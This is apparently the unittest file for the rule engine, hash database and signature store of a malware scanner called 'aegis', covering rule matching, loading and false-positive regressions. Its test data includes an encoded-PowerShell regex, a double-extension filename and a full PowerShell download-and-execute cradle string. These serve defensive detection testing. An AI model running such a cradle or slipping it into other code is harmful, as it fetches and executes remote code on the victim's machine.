"""Rule engine, hash database and signature loading."""

from __future__ import annotations

import json
import tempfile
import unittest
from pathlib import Path

from aegis.engine.rules import (
    HashDatabase,
    HashSignature,
    RuleContext,
    RuleSet,
    load_hash_database,
    load_rules,
    rule_from_dict,
    rule_stats,
)
from aegis.signatures import SignatureStore


def rule(**overrides):
    base = {
        "id": "TEST-1",
        "name": "Test rule",
        "severity": "high",
        "score": 50,
        "scope": "strings",
    }
    base.update(overrides)
    return rule_from_dict(base)


class RuleMatchTests(unittest.TestCase):
    def test_string_is_case_insensitive(self) -> None:
        instance = rule(any=["EvilMarker"])
        context = RuleContext(strings="prefix evilmarker suffix")
        self.assertIsNotNone(instance.matches(context))

    def test_string_is_missing(self) -> None:
        instance = rule(any=["EvilMarker"])
        self.assertIsNone(instance.matches(RuleContext(strings="clean text")))

    def test_all_conditions_required(self) -> None:
        instance = rule(all=["alpha", "beta"])
        self.assertIsNotNone(instance.matches(RuleContext(strings="alpha beta")))
        self.assertIsNone(instance.matches(RuleContext(strings="alpha only")))

    def test_any_condition(self) -> None:
        instance = rule(any=["alpha", "beta"])
        self.assertIsNotNone(instance.matches(RuleContext(strings="only beta")))
        self.assertIsNone(instance.matches(RuleContext(strings="gamma")))

    def test_none_blocks_match(self) -> None:
        instance = rule(any=["alpha"], none=["trusted"])
        self.assertIsNotNone(instance.matches(RuleContext(strings="alpha")))
        self.assertIsNone(instance.matches(RuleContext(strings="alpha trusted")))

    def test_regex(self) -> None:
        instance = rule(any=[r"regex:powershell(?:\.exe)?\s+-enc"])
        context = RuleContext(strings="PowerShell.exe -enc SQBFAFgA")
        self.assertIsNotNone(instance.matches(context))

    def test_hex_matches_raw_bytes(self) -> None:
        instance = rule(any=["hex:DE AD BE EF"])
        self.assertIsNotNone(
            instance.matches(RuleContext(strings="", raw=b"\x00\xde\xad\xbe\xef\x00"))
        )
        self.assertIsNone(instance.matches(RuleContext(strings="", raw=b"nothing")))

    def test_scope_filename(self) -> None:
        instance = rule(scope="filename", any=["invoice.pdf.exe"])
        self.assertIsNotNone(instance.matches(RuleContext(filename="INVOICE.PDF.EXE")))
        self.assertIsNone(
            instance.matches(RuleContext(filename="invoice.pdf", strings="invoice.pdf.exe"))
        )

    def test_scope_path(self) -> None:
        instance = rule(scope="path", any=["\\startup\\"])
        self.assertIsNotNone(instance.matches(RuleContext(path=r"C:\Startup\a.exe")))
        self.assertIsNone(instance.matches(RuleContext(path=r"C:\Temp\a.exe")))

    def test_scope_pe(self) -> None:
        instance = rule(scope="pe", any=["packer:upx"])
        self.assertIsNotNone(instance.matches(RuleContext(pe_text="packer:upx\nsigned:no")))
        self.assertIsNone(instance.matches(RuleContext(pe_text="packer:\nsigned:yes")))

    def test_disabled_rule_never_matches(self) -> None:
        instance = rule(any=["alpha"], enabled=False)
        self.assertIsNone(instance.matches(RuleContext(strings="alpha")))

    def test_invalid_rule_data(self) -> None:
        with self.assertRaises(ValueError):
            rule_from_dict({"name": "no id", "any": ["x"]})
        with self.assertRaises(ValueError):
            rule_from_dict({"id": "x", "name": "no conditions"})
        with self.assertRaises(ValueError):
            rule_from_dict("not a dict")
        with self.assertRaises(ValueError):
            rule_from_dict({"id": "x", "name": "bad hex", "any": ["hex:abc"]})

    def test_defaults_and_clamping(self) -> None:
        instance = rule_from_dict(
            {"id": "x", "name": "y", "severity": "nonsense", "score": 500, "any": ["z"]}
        )
        self.assertEqual(instance.severity, "medium")
        self.assertEqual(instance.score, 100)
        self.assertEqual(instance.scope, "strings")


class HashDatabaseTests(unittest.TestCase):
    def test_add_and_lookup(self) -> None:
        database = HashDatabase()
        signature = HashSignature(name="Test", score=100)
        database.add("sha256", "A" * 64, signature)
        self.assertEqual(len(database), 1)
        found = database.lookup({"sha256": "a" * 64})
        self.assertIsNotNone(found)
        self.assertEqual(found[0], "sha256")
        self.assertEqual(found[1].name, "Test")
        self.assertIsNone(database.lookup({"sha256": "b" * 64}))

    def test_algorithm_normalisation(self) -> None:
        database = HashDatabase()
        database.add("SHA-256", "c" * 64, HashSignature(name="X"))
        self.assertEqual(database.counts()["sha256"], 1)

    def test_invalid_inputs(self) -> None:
        database = HashDatabase()
        with self.assertRaises(ValueError):
            database.add("crc32", "abc", HashSignature(name="X"))
        with self.assertRaises(ValueError):
            database.add("sha256", "", HashSignature(name="X"))


class RuleLoadingTests(unittest.TestCase):
    def test_load_rules_collects_errors(self) -> None:
        with tempfile.TemporaryDirectory() as temp:
            path = Path(temp) / "rules.json"
            path.write_text(
                json.dumps(
                    {
                        "rules": [
                            {"id": "OK-1", "name": "ok", "any": ["x"]},
                            {"id": "BAD-1", "name": "bad"},
                            {"id": "OK-2", "name": "ok2", "any": ["y"]},
                        ]
                    }
                ),
                encoding="utf-8",
            )
            rules, errors = load_rules(path)
            self.assertEqual(len(rules), 2)
            self.assertEqual(len(errors), 1)
            self.assertIn("BAD-1", errors[0])

    def test_missing_file(self) -> None:
        rules, errors = load_rules("no-such-rules.json")
        self.assertEqual(rules, [])
        self.assertTrue(errors)

    def test_load_hash_database(self) -> None:
        with tempfile.TemporaryDirectory() as temp:
            path = Path(temp) / "hashes.json"
            path.write_text(
                json.dumps(
                    {
                        "hashes": {
                            "sha256": {"d" * 64: {"name": "Bad", "score": 90}},
                            "crc32": {"e" * 8: {"name": "Ignored"}},
                        }
                    }
                ),
                encoding="utf-8",
            )
            database, errors = load_hash_database(path)
            self.assertEqual(len(database), 1)
            self.assertTrue(any("crc32" in error for error in errors))

    def test_ruleset_override_by_id(self) -> None:
        ruleset = RuleSet()
        ruleset.add(rule(id="DUP", name="first", any=["a"]))
        ruleset.add(rule(id="DUP", name="second", any=["b"]))
        self.assertEqual(len(ruleset), 1)
        self.assertEqual(ruleset.rules[0].name, "second")

    def test_evaluate_sorts_and_limits(self) -> None:
        ruleset = RuleSet()
        ruleset.add(rule(id="LOW", name="low", score=10, any=["alpha"]))
        ruleset.add(rule(id="HIGH", name="high", score=90, any=["alpha"]))
        matches = ruleset.evaluate(RuleContext(strings="alpha"), limit=1)
        self.assertEqual(len(matches), 1)
        self.assertEqual(matches[0].rule_id, "HIGH")

    def test_rule_stats(self) -> None:
        ruleset = RuleSet()
        ruleset.add(rule(id="A", severity="high", scope="strings", any=["a"]))
        ruleset.add(rule(id="B", severity="low", scope="filename", any=["b"]))
        hashes = HashDatabase()
        hashes.add("md5", "f" * 32, HashSignature(name="X"))
        stats = rule_stats(ruleset, hashes)
        self.assertEqual(stats["rules"], 2)
        self.assertEqual(stats["hashes"], 1)
        self.assertEqual(stats["by_severity"]["high"], 1)
        self.assertEqual(stats["by_scope"]["filename"], 1)


class BuiltinRuleRegressionTests(unittest.TestCase):
    """False-positive guards for the shipped signature database."""

    def setUp(self) -> None:
        self._temp = tempfile.TemporaryDirectory()
        self.store = SignatureStore(
            builtin_dir=Path(__file__).resolve().parent.parent / "signatures",
            user_dir=Path(self._temp.name),
        )

    def tearDown(self) -> None:
        self._temp.cleanup()

    def test_downloadfile_symbol_is_not_a_powershell_cradle(self) -> None:
        context = RuleContext(
            strings="payload->downloadFile.GetChars()\ndownloadFileCount",
            filename="AppXDeploymentServer.dll",
            path=r"C:\Windows\System32\AppXDeploymentServer.dll",
        )
        matches = {match.rule_id for match in self.store.evaluate(context)}
        self.assertNotIn("AEG-CMD-003", matches)

    def test_powershell_script_download_is_detected(self) -> None:
        context = RuleContext(
            strings=(
                "powershell -NoP -c \"IEX (New-Object Net.WebClient)"
                ".DownloadString('http://x')\""
            ),
            filename="payload.ps1",
            path=r"C:\Users\Public\payload.ps1",
        )
        matches = {match.rule_id for match in self.store.evaluate(context)}
        self.assertIn("AEG-CMD-003", matches)

    def test_unrelated_powershell_and_download_strings_do_not_match(self) -> None:
        context = RuleContext(
            strings=(
                "PowerShell is a task automation framework.\n"
                "The Windows API exposes DownloadFile for updates.\n"
                "Press Next to continue."
            ),
            filename="OfficeSetup.exe",
            path=r"C:\Users\veyr0\Downloads\OfficeSetup.exe",
        )
        matches = {match.rule_id for match in self.store.evaluate(context)}
        self.assertNotIn("AEG-CMD-003", matches)


if __name__ == "__main__":
    unittest.main()
